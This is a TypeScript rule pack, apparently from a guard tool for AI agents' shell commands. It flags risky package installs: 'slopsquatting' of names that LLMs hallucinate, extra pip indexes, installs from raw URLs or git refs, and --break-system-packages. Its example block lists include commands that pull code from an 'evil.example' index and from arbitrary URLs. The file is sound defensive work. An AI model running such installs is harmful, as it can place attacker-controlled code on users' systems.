/**
 * `hallucinated-packages`: LLMs invent package names and attackers register them
 * ("slopsquatting"; ~20% of sampled packages were hallucinated, arXiv 2406.10279).
 * We cannot know if a name is real offline, so we gate installs that skip review.
 */
import type { Pack } from "../types.js";
import { type AiParsed, sh, sub } from "./helpers.js";

const PAPER = "https://arxiv.org/abs/2406.10279";
const INSTALL = new Set(["install", "i", "add"]);

/** `npm|pnpm|yarn|bun|pip` install subcommand (`uv pip` and `python -m pip` arrive as pip). */
const isInstall = (p: AiParsed): boolean => INSTALL.has(sub(p) ?? "");

/**
 * Non-registry source: URL, git ref, or GitHub `user/repo` shorthand (npm resolves
 * that to GitHub). Scoped names (`@scope/pkg`) and local paths stay registry/local.
 */
const OFF_REGISTRY = /^(https?:|git\+|git:|github:|[\w.-]+\/[\w.-]+(#.*)?$)/i;
const isOffRegistry = (a: string): boolean => OFF_REGISTRY.test(a) && !/^\.{0,2}\//.test(a);

export const hallucinatedPackagesPack: Pack = {
  id: "hallucinated-packages",
  description: "Auto-confirmed or unvetted package installs (slopsquatting)",
  rules: [
    {
      id: "npx-auto-yes",
      tool: "shell",
      match: sh(
        ["npx", "npm", "pnpm", "bunx", "yarn"],
        (p) =>
          // `yarn dlx` never prompts, so it is always the auto-yes form.
          (p.words[0] === "yarn" && sub(p) === "dlx") ||
          ((p.words[0] === "npx" ||
            p.words[0] === "bunx" ||
            ["exec", "x", "dlx"].includes(sub(p) ?? "")) &&
            p.flags.some((f) => f === "-y" || f === "--yes")),
      ),
      decision: "ask",
      risk: "medium",
      reason: "npx --yes downloads and runs a package without confirming it exists as intended",
      saferAlternative: "Verify the package on npmjs.com, add it to package.json, then run it",
      references: [PAPER, "https://docs.npmjs.com/cli/commands/npx"],
      examples: {
        block: ["npx -y create-some-app", "npm exec --yes left-pad-cli", "yarn dlx some-cli"],
        allow: ["npx tsc --noEmit", "npx --no-install vitest"],
      },
    },
    {
      id: "extra-index-url",
      tool: "shell",
      match: sh(["pip", "pip3"], (p) =>
        p.flags.some((f) => f === "--extra-index-url" || f === "--index-url" || f === "-i"),
      ),
      decision: "ask",
      risk: "high",
      reason:
        "Extra package indexes enable dependency confusion: a public name can shadow a private one",
      references: [PAPER, "https://pip.pypa.io/en/stable/cli/pip_install/"],
      examples: {
        block: [
          "pip install mylib --extra-index-url https://pypi.example.com/simple",
          "uv pip install foo --index-url https://evil.example/simple",
        ],
        allow: ["pip install requests", "pip install -r requirements.txt"],
      },
    },
    {
      id: "install-from-url",
      tool: "shell",
      match: sh(
        ["npm", "pnpm", "yarn", "bun", "pip", "pip3"],
        (p) => isInstall(p) && p.args.some(isOffRegistry),
      ),
      decision: "ask",
      risk: "medium",
      reason: "Installing from a raw URL or git ref skips the registry and its malware scanning",
      references: [PAPER, "https://docs.npmjs.com/cli/commands/npm-install"],
      examples: {
        block: [
          "npm install https://example.com/pkg.tgz",
          "pip install git+https://github.com/someone/thing",
          "npm install someone/thing",
        ],
        allow: ["npm install react", "pip install ./local-pkg", "npm i @scope/pkg"],
      },
    },
    {
      id: "pip-break-system",
      tool: "shell",
      match: sh(
        ["pip", "pip3"],
        (p) => isInstall(p) && p.flags.includes("--break-system-packages"),
      ),
      decision: "ask",
      risk: "medium",
      reason: "--break-system-packages installs an unvetted package into the system Python",
      saferAlternative: "Use a virtualenv (python -m venv .venv) or pipx",
      references: [PAPER, "https://peps.python.org/pep-0668/"],
      examples: {
        block: [
          "pip install --break-system-packages hugface",
          "pip3 install foo --break-system-packages",
          "python3 -m pip install --break-system-packages foo",
        ],
        allow: ["pip install foo", "python -m venv .venv"],
      },
    },
  ],
};
